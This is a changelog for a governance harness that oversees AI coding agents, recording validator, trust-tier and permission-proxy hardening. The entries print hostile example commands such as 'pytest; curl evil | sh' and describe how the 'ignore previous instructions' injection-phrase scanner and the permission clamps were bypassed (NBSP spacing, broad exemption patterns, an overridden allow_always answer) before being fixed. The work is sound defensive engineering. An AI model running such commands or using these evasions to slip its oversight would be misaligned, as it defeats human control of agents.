`validators/README`) updated for accuracy; the PRD-0004 distillation observation extended with the OPP-direct
resolution.

## 2026-11-10 — File OPP-0067: Module-Enumeration Parity Validator (the follow-on named by the #232 doc-hardening pass)

Files OPP-0067 (`proposed`) converting the enumeration-aware-validator recommendation recorded in the
2026-11-09 doc-hardening entry into a first-class governed record. The selectable-module set on disk
(`platform/profiles/**/module.yaml`) is mirrored into five catalog surfaces by the `CLAUDE.md` propagation
reflex, but only one (`SUMMARY.md`) is machine-reconciled (`validate-list-completeness`, OPP-0055); the other
four — `HARNESS.md` Active Modules, the README Module System table, `harness-onboarding/SKILL.md`, and
`discovery-to-composition.md` Step 6 — drift silently. PR #232 is the field proof: the onboarding catalog,
which *forbids* selecting a module not listed, showed 46/54, making eight shipped-and-selectable modules
**unselectable** by a conforming onboarding pass — a capability regression, not a cosmetic doc lag. The OPP is
the "mechanize the reconciliation" arm of operating-principles §3 applied to the module-catalog mirror, the
enumeration sibling of `validate-status-parity` (status, OPP-0054) / `validate-list-completeness` (presence,
OPP-0055) / `validate-catalog-counts` (counts). Filed **design-only**, no code change: three biases remain
open (active-vs-available surface semantics — `HARNESS.md` is manifest-relative; per-surface slug anchoring;
extension-vs-new-validator), so implementation is a follow-on PRD or OPP→impl pass. Index surfaces + the
PRD-0004 distillation observation (allow-list drift is a capability regression; mirror severity is set by what
the surface governs) in the same commit.

## 2026-11-09 — Documentation-hardening pass: close audit-found overclaims, count drift, and module-catalog gaps

Remediates an adversarial documentation audit (three parallel dimension passes — §10 overclaims, cross-doc /
count drift, stale-refs / missing-docs). Documentation only; no code or validator behavior changes.
(1) **Overclaims** — README no longer implies the trust-tier model is runtime-enforced or that a sensitive-path
change auto-forces human review (both are PR-boundary / review-gated); the "Wire CI and you're done" step now
names **Harness Ready** (the second-human gate) as the target state past Bootstrap Complete; operating-principles
no longer asserts a pre-commit hook that does not ship (the validator is `--staged`-capable but no git hook is
provisioned). (2) **Count drift** — validator count corrected to twenty-seven in `SUMMARY.md` and
`platform/validators/README.md` (were twenty-six / twenty-five); the "18-/15-validator chain" prose in
`session-shape.md` / `bootstrap-quickstart.md` corrected to the real 23-validator CI chain; `validate-agent-bus.sh`
(shipped #204 / OPP-0061) added to the SUMMARY and validators-README inventories it was absent from.
(3) **Module-catalog gaps** — the `harness-onboarding` catalog (which forbids selecting unlisted modules) and the
`discovery-to-composition.md` Step 6 matrix were missing selectable modules a consumer could not otherwise map;
added `mcp-server`, `agentic-ui`, `agentic-interfaces`, `cryptographic-identity`, `browser-storage`,
`embedded-key-value`, `node-javascript`, `coffeescript` (plus discovery questions for `web3`, `gitbook`,
`testing-standard`, `interview-driven`, and the frontier-agent architectures). Root cause: `validate-catalog-counts`
checks numeric count-sites but not module *enumerations* or spelled-out numbers, so the CLAUDE.md module-propagation
mirror is unenforced and drifted — an enumeration-aware validator (sibling of `validate-list-completeness` / OPP-0054)
is recommended as a follow-on OPP. Distillation: a superseding observation in `shared-observations.md` records the
corrected exemption-over-breadth guard model (PR #230) that the knowledge base still described in its defeated #213
form. Deliberately left out of scope: ADR-0013's point-in-time "11 diagrams" count (append-only record) and one
redaction-scope call (a maintainer decision).

## 2026-11-08 — Scanner-hardening: close the exemption-canary over-breadth gap and the Unicode-whitespace phrase bypass

Fixes two verified defects from the 2026-11 adversarial QA pass, both in the content-scanner surface.

**(1) Exemption over-breadth guard waved through practical blinders.** `HarnessRegistry.exemption_pattern_overbroad?`
(and its two `grep -E` shell mirrors in `validate-publication-boundary.sh` / `validate-knowledge-redaction.sh`)
flagged a pattern as over-broad only when it matched *every* one of five disjoint single-char canaries
(`z Q 7 - "the quick brown fox"`). A char-class blinder — `[a-z]`, `[A-Za-z]`, `\w`, `\d`, a bare space — matches
essentially all real content yet fails a digit/punct canary, so it slipped the guard and could blind the
skill-content / knowledge-redaction / publication-boundary / doc-references scanners via a one-line ignore file.
**Corrected model:** a pattern is over-broad if it matches *any* line of an innocuous-content canary corpus
(ordinary prose / a path / a config-ish line, carrying no exemption anchor). If an exemption would swallow a line
of ordinary content it is too broad; a specific anchored exemption (`^docs/adr$`, `toast-mcp`) matches none and is
still accepted. The prior model's own test asserting `[a-z]` was "narrow" is flipped. This repairs the behavioral
off-switch-content governance introduced for #213.

**(2) Unicode-whitespace bypassed the skill-content phrase denylist.** The injection-phrase normalizer used ASCII
`\s`, so NBSP (U+00A0) and other Unicode spaces between words left phrases like "ignore previous instructions"
unseen. Normalizer now folds the Unicode-aware `[[:space:]]`, and the role-header line patterns (P06–P08) widen
`^\s*` to `^[[:space:]]*` for the same reason.

Validators only; no governance-contract, posture, or module change — each guard stays BLOCK/fail-closed as declared.
The harness's own anchored ignore files all still pass (dogfood green). Unit + integration coverage added: the
char-class blinders in `test_harness_registry.rb`, cross-engine fail-closed wiring tests, an NBSP adversarial
fixture (`p01-nbsp-separated.txt`), and explicit NBSP phrase/role-header regressions. No new ADR/OPP — a
behavioral bug fix within existing ratified contracts (PRD-0015 / OPP-0033 for skill-content; #212/#213 for the
exemption guard).

## 2026-10-11 — File OPP-0066: `management/accessibility-standard` overlay (harness-native capture of issue #93)

Files OPP-0066 (`proposed`) converting GitHub issue #93 into a first-class governed record. Accessibility is
absent from the harness as a governed concern; the OPP proposes an opt-in `management/accessibility-standard`
overlay modeled directly on `management/security-static-analysis` (sibling of `testing-standard`) for
`web-app`/`agentic-ui` consumers: tool-neutral — the harness validates a `docs/quality/accessibility.md`
declaration (target WCAG level; audit tool from axe/Lighthouse/pa11y/WAVE; scope; last-audited result) and
binds UI-path changes to it via companion rule, while the audit itself runs in consumer CI (§10 Half-enforced,
the same boundary as SAST); `validate-accessibility.sh` mirrors `validate-sast-coverage.sh`. Design-only, no
code change; implementation (module + validator + template + the operating-principles §3 catalog propagation)
is a follow-on PRD or OPP→impl pass, and closes issue #93 when it ships. Index surfaces + PRD-0004
distillation observation in the same commit.

## 2026-09-30 — Confirm OPP-0062's external A2A claims against primary sources (+ correct AGNTCY)

Resolves OPP-0062's open-question 4 (the primary-source precondition for advancing to `accepted`). Verified the
external-spec claims against the a2a-protocol.org `latest` specification + the Linux Foundation A2A launch
announcement: **A2A is network-transport only** (JSON-RPC/gRPC/HTTP+JSON, no local/stdio/file binding — the
file bus stays); the **Agent Card** carries `name/description/url/provider/version/capabilities/skills/`
`securitySchemes/security/extensions` (the `extensions` field supports `tier_ceiling`-as-extension); **signed
Agent Cards** exist (spec §8.4, JWS); and **A2A v1.0.0 is the current released version** (resolving the
March-vs-April date ambiguity). **One reported claim was REFUTED and corrected:** A2A did *not* archive
AGNTCY — AGNTCY is a separate active LF project (Directory/Identity/Messaging/Observability) integrating A2A,
a complementary layer, not something A2A absorbed. The ACP→A2A consolidation (2025-08-29, LF AI & Data) is
strongly corroborated. **Design impact: none** — every confirmation upholds the design; the AGNTCY line was a
provenance fix. OPP-0062 status stays `proposed` (acceptance remains the maintainer's call; the factual
precondition is now cleared). Doc-only; distillation observation same commit.

## 2026-09-25 — Enforce "high maxTier requires rationale" (ADR-0020 follow-on)

Implements the policy ADR-0020 tracked as a deferred follow-on: `validate-trust-tier` now requires an agent
pack's `maxTier` ceiling to carry a `maxTierRationale` when it reaches the autonomously-actionable tiers
(**>= 3**), exactly mirroring the existing `tier.declared >= 3` rationale rule — one coherent justification
threshold across the trust model. The ceiling still caps and never grants (Tier 4/5 stay human-gated); this
only forces a *written reason* for a broad ceiling, which is the drift ADR-0020's "watch" note flagged. Logic
lives in the unit-tested `HarnessRegistry.agent_maxtier_status` helper (new `:missing_rationale` state; blank/
whitespace counts as missing; a below-declared incoherence is still reported first). The three shipped packs
(`base`, `generic-llm`, `openclaw`) all declare `maxTier: 5`, so each gains a `maxTierRationale` explaining why
its ceiling is permissive (reusable/general-purpose packs whose real reach is bounded per-dispatch by
`tier_ceiling` and the human gates). Also corrected the validator's stale header comments, which still
described the pre-#214 inverted floor rule. Threshold `>= 3` per maintainer decision. 5 new helper tests
(185 total, all green); trust-tier validation green on the harness's own manifest. Distillation observation in
the same commit. Non-breaking for existing consumers only if their agent packs already carry a rationale at a
>= 3 ceiling — a consumer with an unjustified broad ceiling will now see a validation error directing them to
add one (the intended behavior).

## 2026-09-24 — Reconcile OPP-0060 status: `proposed` → `accepted` (its code shipped #198/#201)

Status-drift reconciliation. OPP-0060 (non-native local-CLI transport adapter) still read `proposed` across
its record, `candidates.md`, `README.md`, and `SUMMARY.md`, but its implementation shipped and was hardened
months ago — the reference-orchestrator port (#198) and the argv-flag-injection fix (#201) are both on `main`
(`reference/agent-coordination/cli_invokers.py` etc.). `validate-status-parity` passed throughout because all
four surfaces *agreed* on `proposed` — the validator checks agreement, never whether the status reflects
shipped reality. Flipped all four surfaces to `accepted` with the shipping-PR references; verified the code is
on `main` before the flip (not a new acceptance decision — a reconciliation to a fait accompli). No code
change. PRD-0004 distillation observation in the same commit.

## 2026-09-23 — File OPP-0065: govern the ruvnet/claude-flow (`ruflo`) runtime as a non-native adapter + positioning artifact

Files OPP-0065 (`proposed`) capturing an integration assessment of `ruflo` (ruvnet/rUv), analyzed via three
parallel research agents and **web-verified against ruflo's own repo/README/LICENSE/package.json**. Finding:
`ruflo` is `claude-flow` rebranded — a **runtime** agent meta-harness (swarms, vector memory, federation,
~210–314 MCP tools; MIT; ~daily alpha releases; single-owner), the LangGraph/CrewAI genre, the opposite of
auto-harness's governance genre. Its trust/audit features are algorithmic/security, not human-ratified — so it
is a governed **target**, not a competitor or a dependency. **Move 1:** govern it via the existing non-native
CLI adapter (its headless CLI) + ACP bridge (its MCP server) under trust tiers — near-zero new primitives,
dogfoods the Layer-4 thesis. **Move 2:** a positioning artifact (analog of OPP-0056). **Out of scope
(anti-goal):** do NOT vendor/build-on ruflo (Node+WASM+web-server+LLM-keys would invert the dependency-free
posture) or adopt its ADR/metaharness plugins (a weaker, algorithmic duplication of auto-harness's core); if
pursued, govern a pinned version, never `main` (the OPP-0063 discipline). Design-only, no code or dependency
change; disposition awaits a decision on four open questions. Index surfaces + PRD-0004 distillation
observation in the same commit; no private names carried in.

## 2026-09-16 — File OPP-0063: consumer-upgrade safety (compat affordances + layout-agnostic validators)

Files OPP-0063 (`proposed`) capturing a five-finding consumer-upgrade report, field-reported across four
consumer-repo upgrades from older pins to current `main` and **independently re-derived here against the real
validators on disk** (per the peer-handoff verification discipline) before filing. One root cause: the
harness's always-on structural validators assume its own dogfooded layout (repo-root `platform/`,
`SUMMARY.md`, `docs/`) is the consumer's, and a breaking rename shipped with no compat affordance. Triaged
defect-vs-deliberate-posture: **F2 is the load-bearing defect** — the `data/relational-postgres` →
`data/relational-sql` rename (PRD-0033) deleted the old module id with no alias, crashing 9/14 validators for
a consumer that actively selects it → proposes a one-release deprecation alias + BREAKING note. **F1**
`validate-list-completeness` hard-codes a root `SUMMARY.md` (rejects a GitBook-from-`docs/` TOC); **F3**
`validate-catalog-counts` misreads a `.harness/`-mount consumer as count-drift; **F4** `validate-placeholders`
ISO-date arm over-matches legit date-format docs (`.placeholder-ignore` is the documented remedy); **F5**
the existing `consumer-upgrade-runbook.md` needs augmenting for these break classes, not building anew.
Design-only, no code change; disposition awaits a decision on four open questions. Index surfaces
(`candidates.md`, `docs/README.md`, `SUMMARY.md`) and the PRD-0004 distillation observation updated in the
same commit. No private consumer names/hostnames carried into any record.

## 2026-09-16 — File OPP-0064: AntiGravity headless (`agy`) CLI — correct the stale "no headless CLI" claim + adapter

Files OPP-0064 (`proposed`) from a peer field report that AntiGravity now ships a headless CLI (`agy`),
**independently web-verified against AntiGravity's own headless documentation and the public
`google-antigravity/antigravity-cli` issue tracker** before filing. The harness's agent-coordination docs use
AntiGravity as the canonical "no headless CLI / IDE-only" example in ≥5 places — now **factually false**
(`agy -p "<prompt>"` is a documented non-interactive mode). Triaged: **F1 (confirmed)** correct the stale
claim (a §10-inward doc-honesty fix, like #207); **F2** add a third permission archetype (prompt-collapsing:
a permission-prompt model that can't prompt headlessly collapses to deny-all/allow-all) to the adapter-contract
taxonomy; **F3** judge headless success on OUTPUT not exit code — the docs say fail→non-zero but issue #408
shows exit-0-empty when piped and #318 shows a non-TTY hang; **F4 (design-only, deferred)** an `agy` adapter
branch in `cli_invokers.py` — but the peer's reported `--print=<task>` argv is **contradicted by the vendor's
own docs** (space-separated `-p "<prompt>"`), and `--mode plan`/`--add-dir` are undocumented, so the argv must
be resolved against a live `agy` run before implementation. Design-only, no code change; a verification table
records the confirmed/contradicted/unconfirmed split. Index surfaces + PRD-0004 distillation observation in
the same commit; the peer's do-not-publish draft was not used as a source, no private names carried in.

## 2026-09-03 — Redact the residual private org-path leak + broaden the knowledge-redaction scan (WARN)

Closes the deferred redaction residual (audit PR-5 / #206) — scope: **redact the sharpest tokens + broaden
the scan**, per maintainer decision. Investigation found a private org repo-path (an `<org>/<repo>` form),
plus a commit hash and an org-named record id, on ~50 lines across 12 tracked docs — a real leak #206
missed — while the project codename and the public roadmap codenames (`YouBase`/`OpenEMR`/`Tula`) also
appear as legitimate design context (roadmap versions, OPP motivation) across hundreds of lines. Since the
repo is public + forked + release-tagged (history can't be recalled — working-tree redaction is cosmetic,
per #206's own reasoning), the response is split. **Existing text:** genericized only the sharpest
identifying tokens — dropped the `<org>/` org-path prefix (→ the bare project codename, kept), replaced the
commit hash with `redacted`, and the org-named record id with the org-free `CANON-000` — across ADR-0012,
diagrams, OPP-0007, OPP-0010, OPP-0036, candidates, change-log, PRD-0006, PRD-0007, roadmap,
shared-observations, and the audit sweep. Left the lower-signal codename narrative references and the legit
denylist-documentation mentions. **Prevention:** `validate-knowledge-redaction.sh` now runs a second,
**broadened WARN scan** over the design/publication corpus (ADRs, OPPs, PRDs, diagrams, roadmap) for a
**sensitive-class** subset (the org-path prefix + private project names + gitignored names) — NOT the public
codenames, which legitimately appear there — to catch a *future* re-introduction; the per-file diff walk is
refactored into a shared `scan_added_lines` function used by both the strict (2-file, full denylist) and
broadened passes, so they cannot drift. Diff-based (never re-flags the existing corpus) + WARN (surfaces,
never fails CI). Distillation (once a leak is public, redaction is cosmetic — genericize the sharpest
tokens, invest in scoped prevention) in `shared-observations.md`.

## 2026-09-03 — Reconcile the ACP `tier-policy.yaml` with the engine (bind + fix drift)

Closes the deferred ACP residual from audit PR-4 (#210): `platform/agents/acp/tier-policy.yaml` had
drifted from the reference engine (`reference-proxy/policy.py` `DEFAULT_POLICY`) and now **described the
pre-hardening classifier** — its `escalation.command` still said "match the command string, highest tier
wins" (the `max(matched)` model #201/#210 removed) with a Tier-1 lowering *rule*, and its
`governanceEntrypoint.appliesTo` was `[edit, move, delete]`, omitting the kind-independent
execute-command-targeting escalation #210 added. An adopter reading the YAML would have built the
vulnerable version. **Fix (scope: bind + fix drift):** the YAML's `command` section is rewritten to the
engine's floor model (baseline is a FLOOR; only the tier-4/5 RAISE regexes, matched byte-for-byte to
`DEFAULT_POLICY["command_rules"]`), with the Tier-1 lowering documented as engine-owned *logic*
(`benignExecuteLowering`, `engineOwned: true`) not a data rule; `governanceEntrypoint.appliesTo` now
includes `execute` and documents command-string targeting. The engine's dead Tier-1 `command_rules` entry
(vestigial post-#210 — the raise-loop only considers tiers above the baseline) is removed. A **conformance
test** (`test_policy.py::TestPolicyYamlConformance`) now binds the two on every data-expressible field
(baseline tiers, tier option-sets + `allow_always` bans, governance-entrypoint paths, RAISE rules,
sensitive-path bump), so the mirror can no longer silently drift; PyYAML is a **pinned test-only**
dependency, installed into a throwaway venv in the CI Python job so the reference runtime stays
dependency-free stdlib. The hardening *logic* stays engine-owned (not YAML-expressible), documented in the
YAML prose and the reference README (residual note updated). 23 → 29 ACP tests; verified the conformance
test both passes and catches an injected drift. Distillation (reconcile a doc/config mirror to code by
binding it with a conformance test, and split the data it can carry from the logic it cannot) in
`shared-observations.md`. Companion for the `.github/workflows/` edit satisfied by this entry.

## 2026-09-03 — Correct the agent `maxTier` ceiling semantics: caps, never grants (AH-ADV-04; ADR-0020)

Fixes the deferred AH-ADV-04 inversion. `validate-trust-tier.sh` asserted an agent pack's `maxTier` must
be **≥** the manifest's highest non-agent tier — a *lower*-bound (floor) check on a control named for an
*upper* bound (a ceiling). Because the harness's own kernel is tier 5, the only passing value was
`maxTier: 5` (the maximum), so all three shipped agent packs declare it and an operator could not express a
restricted agent (`maxTier: 2`) without a validation error — the least-privilege choice failed the check.
**Corrected semantics (ADR-0020):** `maxTier` is an upper ceiling on the agent's autonomous reach — it caps
but never grants (the Tier 4/5 human gates apply independently). The validator now asserts range (0–5) and
`maxTier ≥ the agent's own declared tier` (a real ceiling-coherence check), removes the `< max_active_tier`
violation, and emits an **informational note** (not a failure) when the ceiling sits below the workload —
that higher-tier work defers to the human gate. The decision is centralized in a unit-tested
`HarnessRegistry.agent_maxtier_status` helper (the validator is platform-root-fixed, not directly
fixture-testable). Non-breaking: shipped packs keep `maxTier: 5` (5 ≥ 2, no note fires). Updated
`trust-model.md`, `validators/README.md`, `harness-governance/SKILL.md`; ADR-0020 + index rows
(`docs/README.md`, `SUMMARY.md`). Distillation (a control's name and the direction of its check must agree;
sanity-test the least-privilege case) in `shared-observations.md`. **Deferred:** a "high ceiling requires
rationale" policy (mirroring `tier.declared ≥ 3`), noted in the ADR.

## 2026-09-03 — Validator hardening: reject over-broad exemption patterns across the five ignore-file validators

Closes the pattern-level residue #212 left open. #212 governed the exemption *files* (kernel
`sensitivePaths` + companion — an unreviewed edit now fails); this governs their *content*, because a
*reviewed* pattern can still be a catch-all. All five ignore-file validators now reject an over-broad
exemption at load time (fail closed, exit 2): the four regex consumers (`validate-skill-content.sh`,
`validate-publication-boundary.sh`, `validate-knowledge-redaction.sh`, `validate-doc-references.sh`) via a
new shared `HarnessRegistry.exemption_pattern_overbroad?` (Ruby) and a mirrored inline bash guard, and the
glob consumer (`validate-placeholders.sh`) via a structural no-literal-segment check. Detection is
**behavioral, not structural** — each pattern runs through the same match engine the validator applies it
with, against five deliberately-disjoint canary strings; a pattern matching all five is a catch-all (`.`,
`.*`, `^`, `$`, plus equivalent forms like `x|.` / `.{0,}` / `[\s\S]` that a form-denylist would miss).
`validate-knowledge-redaction.sh`'s guard moved ahead of its git-state early-exit so a broken off-switch
fails regardless of diff state. Verified against main's shipped exemption files (zero false positives).
Tests: 17 registry unit cases (the evasion matrix + the real shipped patterns as negatives) + 6 wiring
cases (each validator fails closed). No new validator, module, or catalog count (still 27). Distillation
(govern the off-switch's *content* behaviorally, not just its file) in `shared-observations.md`. This
closes the exemption-regex-anchoring item deferred in the PR-5 entry below.

## 2026-09-02 — CI + bootstrap hardening: pin the supply chain, least-privilege the token, govern the off-switches (audit PR-5)

Closes the audit's supply-chain / CI-hardening findings (authorized `.github/` change). **`.github/workflows/harness.yml`:** every third-party action pinned to an immutable commit SHA (`actions/checkout` and `ruby/setup-ruby`, tag in a comment) — was floating major tags; `markdownlint-cli2` pinned to `@0.23.2`; a top-level `permissions: contents: read` (least privilege — no job writes); `persist-credentials: false` on every checkout; and a new **`python-tests` job** wires the previously-uncovered reference Python into CI (the ACP governance-proxy engine, the dreaming orchestrator, the agent-coordination bus — audit RT-09). **`install.sh`:** the consumer update guidance now recommends pinning a **released tag**, not `git submodule update --remote` (which tracks the `main` tip unreviewed — the S4 contradiction). **Kernel `base/module.yaml`:** the four validator **exemption files** (`.skill-content-ignore`, `.publication-boundary-ignore`, `.knowledge-redaction-ignore`, `.doc-reference-ignore`) are now `sensitivePaths` + companion-triggered — silencing a security validator now warrants the same review as editing a governance entrypoint (was an unowned kill-switch). Distillation (a control's off-switch must be governed as tightly as the control) in `shared-observations.md`. **Deferred:** anchoring the ignore-file *exemption regexes* themselves (a validator change) and branch-protection/ruleset confirmation (out-of-repo, `gh api`).

## 2026-09-02 — File OPP-0062: A2A Agent-Card descriptor layer + `tier_ceiling` extension

Filed **OPP-0062** (proposed, design-only) — a follow-on to PRD-0039/OPP-0060 proposing to align the
agent-coordination bus's ad-hoc per-agent descriptor layer to the **A2A Agent Card** (identity / skills /
capabilities / securitySchemes) **without changing the transport or the control schema**: the file bus
stays (A2A binds only to HTTP/gRPC — no local/stdio/file binding) and `tier_ceiling` is modelled as a named
Agent Card **extension** (no standard equivalent — the Layer-4 governance gap). The 7 message types are
annotated to A2A task states (no wire change); `sync` has no A2A equivalent and stays bespoke.
**Field-reported by a coordinator session in a live multi-agent consumer deployment and independently
re-derived here** (credited generically; next-free number re-derived vs main; redaction re-scrubbed). The
external-spec claims (ACP→A2A merger, no-local-binding, Agent Card fields) are held **pending primary-source
confirmation** and the A2A v1.0 date is **not cited normatively** (secondary sources conflict) — resolving
these + the four open questions gates any advance to `accepted`. Indexed in candidates.md, docs/README.md,
SUMMARY.md. Distillation lesson (bind the overlapping layer to an emerged standard; declare the parts it
can't express as labelled extensions) in `shared-observations.md`.

## 2026-09-02 — ACP reference-proxy hardening: close four permission-seam defeats (audit PR-4)

Fixes four confirmed defects in the ACP governance proxy (`platform/agents/acp/reference-proxy/`,
reference/adoption code) from the 2026-09-01 audit. **`classify`:** the execute tier is now a FLOOR — a
command lowers to Tier 1 only when its head is a recognized test/lint/build runner and it has no shell
metacharacters, so `rm -rf dist # run test` and `pytest; curl evil | sh` stay at the baseline (were
auto-approvable Tier 1 via `tier = max(matched)`); and the governance-entrypoint escalation is now
kind-independent (an `execute` whose command targets an entrypoint — `sed -i … HARNESS.md` — is Tier 5,
via a de-anchored command search). **`load_policy`:** enforces "may tighten, never loosen" IN CODE —
rejects an override that lowers a kind's tier or lifts an `allow_always` ban (was a YAML comment).
**`proxy.py`:** the client's permission RESPONSE is now clamped to the option set the proxy actually
offered (was forwarded verbatim — a client could answer `allow_always` to a request rewritten to
`reject_once`); the audit sink records each clamp; and a JSON-RPC batch (list) frame no longer crashes the
pump. Tests: 17 → 23 (regressions for every classifier/loader fix). README documents the hardening + the
residuals an adopter must still close (self-declared `kind` is trusted; the child is an unsandboxed
`Popen`; `tier-policy.yaml` is still a mirror not the effective source). **Deferred:** wiring the Python
tests into CI (a `.github/` change — folded into the CI-hardening pass); and reconciling the YAML schema
with the engine. Distillation (presentation ≠ enforcement — clamp the return leg; a "never loosen" comment
is not a constraint until code rejects it) in `shared-observations.md`.

## 2026-09-02 — Validator hardening: close four scanner bypasses (audit PR-3)

Fixes four confirmed validator defects from the 2026-09-01 audit, none of which the green self-test suite
caught. **`validate-skill-content.sh`:** (1) phrase patterns now also scan a whitespace-normalized whole
text, so a phrase split across newlines / markdown-wrapped can no longer bypass the per-line match; (2)
role-header patterns are case-insensitive with an optional post-colon separator (`/^\s*System:\s*/i` — was
`/^System:\s/`, which missed `system:` and `System:do`); (3) the scan-set now always includes the root
governance entrypoints (AGENTS/CLAUDE/HARNESS/TOOLS/operating-principles) + every shipped `SKILL.md`,
independent of module activation — the surfaces an agent actually loads at session start. **`validate-
knowledge-redaction.sh`:** a diff line is treated as a file header only when a real `---`/`+++` header pair
(matched structurally with its trailing space), not the broad `+++*` glob — so an added line beginning `++` is now scanned (was skipped).
**`validate-module-graph.sh`:** added dependsOn cycle detection (DFS; self-loops + multi-node cycles), which
the presence-only check passed. **`validate-trust-tier.sh`:** a missing agent `maxTier` now warns instead of
silently skipping the ceiling check. Regression tests added for the skill-content multi-line + role-header
fixes; the redaction fix verified end-to-end (a `++`-prefixed name is now caught). **Deferred to their own
records:** broadening the redaction *scan set* beyond the two watched files (false-positive risk), and the
AH-ADV-04 maxTier ceiling-vs-floor *inversion* redesign (a semantic decision). Distillation lesson (a
scanner's own parser/scope is an attack surface; one-canonical-line fixtures miss the evasions) in
`shared-observations.md`.

## 2026-09-02 — Resolve the three-way Tier-3 authorization contradiction (Direction 2)

Fixes the audit's headline finding: `README.md`, the `harness-governance` skill, and `AGENTS.md` gave three
different Tier-3 (git-writing) authorizations ("None" / "Yes, with care" / "Requires explicit instruction").
Per maintainer decision (Direction 2), the derived tables now state the **kernel model** uniformly — Tier 3
is authorized within the agent's ceiling, PR review gates the merge, and the human-authorization gate proper
is at **Tier 4** — and this repo's **operational tightening** (explicit human instruction before any commit /
push / PR; merges to `main` always maintainer-named) is stated **once**, as a deliberate tightening, in
`AGENTS.md`'s Operating-discipline note, with a pointer from the skill's Gotchas so an agent loading it sees
the stricter stance. The kernel's own design is unchanged (it already places the gate at Tier 4 and permits
the operator to lower the ceiling). Governance-entrypoint (`AGENTS.md`) companion satisfied by an
operating-principles §3 entry distilling the rule: a derived table states the shared MODEL; a deployment
policy is a separate, singly-sourced layer, never a different value in a model cell.

## 2026-09-02 — Doc honesty: align enforcement claims with what the validators actually check (audit PR-2)

Second remediation from the 2026-09-01 adversarial audit — the harness's own docs overclaimed what its
validators enforce (a §10 failure turned inward). Fixes: the README `validate-trust-tier.sh` row now says
**PR-boundary declaration-coherence** and states plainly that it does not prevent session-level
self-elevation (honor-code) and does not ceiling-check a module that omits `maxTier`; `threat-model.md`
moved the shipped **trust-tier** and **skill-content** validators out of "Mitigations Not Yet Deployed"
(per the file's own update rule); and the onboarding skill restored the kernel's **second-human-review**
gate to the "Harness Ready" definition (CI-green alone is not Harness Ready) and added the security
validators (skill-content, trust-tier, sensitive-paths) to its runbook. **Deferred to your decision:** the
three-way Tier-3 authorization contradiction — kernel + README + SKILL frame Tier 3 as PR-gated autonomy
(human-authorization gate at Tier 4), while AGENTS.md tightens it to "requires explicit instruction";
reconciling direction is an operating-policy call. Distillation lesson (a framework's descriptions of its
own enforcement are an unguarded claim surface that drifts toward overclaiming — §10 applied inward) in
`shared-observations.md`.

## 2026-09-01 — Security: redact leaked consumer/project names + fleet topology from the tracked tree

Priority-one remediation from the 2026-09-01 adversarial audit: private partner-project names and a client's
production fleet topology had been copied out of parked (correctly untracked) briefs into tracked governance
docs — OPP-0044, ADR-0019, ADR-0012, ADR-0015, OPP-0046, several superpowers plans/specs, the DT overlay
docs, and one shared-observations context line. Redacted all of them to neutral descriptors (e.g. a partner
geospatial-twin project, a municipal / civic planning platform, an IaC fleet repo, the production host
fleet), preserving readability and the governance content — the lessons were always the reusable primitives,
not the client identities. A collision was handled with care: the generic bootstrap "Hermes" example is a
different token from the fleet host of the same name and was left untouched. Recurrence prevention: added a
**gitignored local denylist** mechanism (`.knowledge-redaction-denylist`, OPP-0048 mechanism 2) to
`validate-knowledge-redaction.sh` so the names give a local pre-commit signal without ever living in the
public tree, and `.gitignore`d the untracked do-not-publish working dirs (`.agents/`,
`project-status-2026-08-04/`, the seed brief, the held-drafts memo) that a `git add -A` could have
published. **Git history retains the names, by decision.** The repo has been public for ~3 months with a
fork and released tags (`v0.6.0`) reachable to the leaked commits, so a `filter-repo` rewrite could not
recall what was already cloned / forked / cached, while breaking every consumer `.harness` submodule pin,
the fork, and the release tag — maximum disruption for a fraction of the benefit. The exposed data is
treated as disclosed: the working-tree redaction + the going-forward gitignored denylist are the
remediation; any infra-side attention for the fleet hostnames is a separate, out-of-repo track. Broadening
the redaction scan beyond the two watched files, and the validator diff-header / scan-set fixes, are tracked
to the validator-hardening pass.

## 2026-09-01 — Roadmap currency pass: reflect the shipped coordination/protocol wave

Brought `docs/roadmap.md`'s "Shipped since v0.5.0" section current — it had gone stale after the
frontier-agent cluster. Added the **live agent coordination + protocol governance** wave now on `main`:
`agents/acp` (Agent Client Protocol bridge, OPP-0056 / PRD-0037/0038, + the G6-by-design keyless
`prev_hash` audit schema OPP-0057 / PRD-0040), `management/agent-coordination` (control-loop bus +
non-native CLI adapter OPP-0060 + `validate-agent-bus.sh` OPP-0061), and `management/memory-consolidation`
("dreaming", OPP-0058 / PRD-0041). Bumped the validator count 24 → 27 and listed the new governance
validators (observation-hygiene, status-parity, list-completeness, agent-bus). **Verified against disk:**
left the "Cybersec (PRD-0022) designed, not built" line unchanged — the tree has no `domains/cybersec-*`
module and PRD-0022 is still `Proposed`, so the line is accurate (only the Phase-1 design docs merged;
the module — Phase 2 — was never built). Release-version sequencing remains the maintainer's open task
(untouched). No catalog counts or governed artifacts changed; a currency-only doc edit.

## 2026-09-01 — Accept + implement OPP-0061: validate-agent-bus.sh conformance linter

Flipped **OPP-0061** to **accepted** (Q1–Q3 ratified as proposed) and implemented it in the same change
(OPP → implementation without a PRD). Delivered: `platform/validators/validate-agent-bus.sh` — a
`--scan-file` linter over a bus-transcript JSONL implementing the full check-set (envelope shape, per-type
payload keys, correlation-id rule, per-id lifecycle validity incl. the `block`→retry-same-id path,
`tier_ceiling` sanity, `sync` shape) — plus a committed fixture corpus
(`platform/validators/test/fixtures/agent-bus/`) and a `TestValidateAgentBus` self-test (8 cases). The
`sync` caps the contract had deferred are now **set** at WARN in v1 (8 KiB state / coalesce, configurable);
structural breaches are ERROR (exit 1), advisory caps/high-tier are WARN (exit 0), usage is exit 2. §10
reclassification: the message-schema / lifecycle / `tier_ceiling` checks move **Asserted-only →
Half-enforced** (a checking mechanism now exists, its correctness CI-fixture-proven), updated in the module
README and `control-loop-contract.md`. Coupled `validators 26 → 27` (and help-tests 78 → 81) count
propagation across how-to-read, diagrams, cover SVG, README, validators/README. Distillation lesson
(partition linter checks ERROR-vs-WARN + a 0/1/2 exit so a deferred "no cap in v1" limit lands as advisory
without breaking conformant history) in `shared-observations.md`. Deferred: the live-`.coordination/`-tree
walker, a `--watch` daemon, the `.acked`/`.sent` symlink residual, a non-Claude live acceptance run.

## 2026-09-01 — File OPP-0061: validate-agent-bus.sh contract-conformance linter

Filed **OPP-0061** (proposed), the design contract for the deferred agent-coordination bus linter
(promotes OPP-0059's `validate-agent-bus.sh` deferral; parent PRD-0039). A `--scan-file` conformance
checker over a bus-transcript JSONL — envelope / per-type payload keys / correlation-id rule / lifecycle
validity / `tier_ceiling` sanity / `sync` shape, a direct transcription of `control-loop-contract.md`.
